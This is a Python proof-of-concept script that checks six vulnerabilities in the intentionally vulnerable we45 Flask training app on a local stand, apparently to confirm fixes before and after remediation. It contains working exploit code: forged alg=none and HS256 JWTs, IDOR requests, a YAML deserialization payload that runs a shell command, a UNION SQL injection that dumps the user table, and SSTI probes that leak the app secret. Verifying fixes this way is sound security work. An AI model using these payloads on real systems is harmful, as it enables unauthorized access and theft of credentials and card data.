"""Reproducible PoC verification script for we45/Vulnerable-Flask-App (Variant 17).

Runs strictly against the local isolated stand at http://127.0.0.1:5050.
Outputs JSON evidence to evidence/<state>/poc_output.json.
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import os
from pathlib import Path
import time

import requests

BASE_URL = os.environ.get("BASE_URL") or os.environ.get("TARGET_URL") or "http://127.0.0.1:5050"
ROOT = Path(__file__).resolve().parent.parent


def _load_env() -> dict[str, str]:
    vals: dict[str, str] = {}
    env_file = ROOT / ".env"
    if env_file.exists():
        for raw in env_file.read_text(encoding="utf-8").splitlines():
            line = raw.strip()
            if not line or line.startswith("#") or "=" not in line:
                continue
            k, v = line.split("=", 1)
            vals[k.strip()] = v.strip()
    return vals


def _b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _forge_hs256(payload: dict, secret: str) -> str:
    hdr = _b64url(json.dumps({"alg": "HS256", "typ": "JWT"}).encode("utf-8"))
    body = _b64url(json.dumps(payload).encode("utf-8"))
    sig = _b64url(hmac.new(secret.encode("utf-8"), f"{hdr}.{body}".encode("ascii"), hashlib.sha256).digest())
    return f"{hdr}.{body}.{sig}"


def _forge_none(payload: dict) -> str:
    hdr = _b64url(json.dumps({"alg": "none", "typ": "JWT"}).encode("utf-8"))
    body = _b64url(json.dumps(payload).encode("utf-8"))
    return f"{hdr}.{body}."


def _claims(username: str = "admin", sub: str = "1") -> dict:
    now = int(time.time())
    return {"sub": sub, "user": username, "iss": "we45", "iat": now, "nbf": now, "exp": now + 3600}


def run(state: str) -> None:
    env = _load_env()
    admin_user = "admin" if state == "before" else (env.get("APP_ADMIN_USER") or "admin")
    admin_pass = "admin123" if state == "before" else (env.get("APP_ADMIN_PASSWORD") or "admin123")
    alice_user = env.get("APP_DEMO_USER") or "alice"
    alice_pass = env.get("APP_DEMO_PASSWORD") or ""

    out: dict[str, dict] = {}

    # VULN-01: unsigned alg=none JWT on GET /get/1
    none_tok = _forge_none(_claims())
    r1 = requests.get(f"{BASE_URL}/get/1", headers={"Authorization": none_tok}, timeout=5)
    out["VULN-01"] = {
        "marker": "CWE-347 / CWE-639",
        "name": "Unsigned alg=none JWT bypass on GET /get/1",
        "status_code": r1.status_code,
        "response_snippet": r1.text[:260],
        "exploited": r1.status_code == 200 and "cc_num" in r1.text,
    }

    # VULN-02: IDOR on GET /get/2 and POST /fetch/customer
    if state == "before":
        low_tok = _forge_hs256(_claims(username="lowpriv", sub="999"), "secret")
    else:
        rl_u = requests.post(f"{BASE_URL}/login", json={"username": alice_user, "password": alice_pass}, timeout=5)
        low_tok = rl_u.headers.get("Authorization", "")
    r2_get = requests.get(f"{BASE_URL}/get/2", headers={"Authorization": low_tok}, timeout=5)
    r2_post = requests.post(f"{BASE_URL}/fetch/customer", json={"id": 2}, headers={"Authorization": low_tok}, timeout=5)
    out["VULN-02"] = {
        "marker": "CWE-639",
        "name": "IDOR access to customer id=2 on /get/2 and /fetch/customer",
        "get_status": r2_get.status_code,
        "post_status": r2_post.status_code,
        "response_snippet": r2_post.text[:260],
        "exploited": (r2_get.status_code == 200 or r2_post.status_code == 200) and "cc_num" in r2_post.text,
    }

    # VULN-03: Forged HS256 JWT with hardcoded secret 'secret'
    forged_tok = _forge_hs256(_claims(), "secret")
    r3 = requests.post(f"{BASE_URL}/fetch/customer", json={"id": 1}, headers={"Authorization": forged_tok}, timeout=5)
    out["VULN-03"] = {
        "marker": "CWE-798",
        "name": "JWT forged using hardcoded SECRET_KEY_HMAC='secret'",
        "status_code": r3.status_code,
        "response_snippet": r3.text[:260],
        "exploited": r3.status_code == 200 and "cc_num" in r3.text,
    }

    # VULN-04: Unauthenticated YAML deserialization RCE on POST /yaml_hammer
    yaml_payload = b"!!python/object/apply:subprocess.check_output [['id']]"
    r4 = requests.post(
        f"{BASE_URL}/yaml_hammer",
        files={"file": ("poc.yml", yaml_payload, "application/x-yaml")},
        timeout=5,
    )
    uid_pos = r4.text.find("uid=")
    r4_snip = r4.text[max(0, uid_pos - 40) : uid_pos + 180] if uid_pos >= 0 else r4.text[:300]
    out["VULN-04"] = {
        "marker": "CWE-306 / CWE-502",
        "name": "Unauthenticated unsafe yaml.load() RCE on /yaml_hammer",
        "status_code": r4.status_code,
        "response_snippet": r4_snip,
        "exploited": r4.status_code == 200 and "uid=" in r4.text,
    }

    # Login as admin for SQLi check
    r_login = requests.post(f"{BASE_URL}/login", json={"username": admin_user, "password": admin_pass}, timeout=5)
    admin_tok = r_login.headers.get("Authorization", "")

    # VULN-05: SQL Injection in POST /search
    sqli = "' UNION SELECT username, password, 'x' FROM user --"
    r5 = requests.post(f"{BASE_URL}/search", json={"search": sqli}, headers={"Authorization": admin_tok}, timeout=5)
    out["VULN-05"] = {
        "marker": "CWE-89",
        "name": "SQL injection in POST /search dumping user table",
        "status_code": r5.status_code,
        "response_snippet": r5.text[:260],
        "exploited": r5.status_code == 200 and "admin123" in r5.text,
    }

    # VULN-06: SSTI in 404 handler (GET /{{7*7}} and GET /{{config}})
    r6_math = requests.get(f"{BASE_URL}/%7B%7B7*7%7D%7D", timeout=5)
    r6_cfg = requests.get(f"{BASE_URL}/%7B%7Bconfig%7D%7D", timeout=5)
    sec_pos = r6_cfg.text.find("SECRET_KEY_HMAC")
    r6_snip = r6_cfg.text[max(0, sec_pos - 30) : sec_pos + 260] if sec_pos >= 0 else r6_cfg.text[:300]
    out["VULN-06"] = {
        "marker": "CWE-1336",
        "name": "SSTI via render_template_string in 404 error handler",
        "math_status": r6_math.status_code,
        "cfg_status": r6_cfg.status_code,
        "response_snippet": r6_snip,
        "exploited": ("/49" in r6_math.text) and ("SECRET_KEY_HMAC" in r6_cfg.text),
    }

    out_path = ROOT / "evidence" / state / "poc_output.json"
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(out, ensure_ascii=False, indent=2), encoding="utf-8")
    for k, v in out.items():
        tag = "EXPLOITED" if v["exploited"] else "BLOCKED"
        print(f"{k} [{v['marker']}]: {tag}")


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--state", choices=["before", "after"], required=True)
    args = ap.parse_args()
    run(args.state)
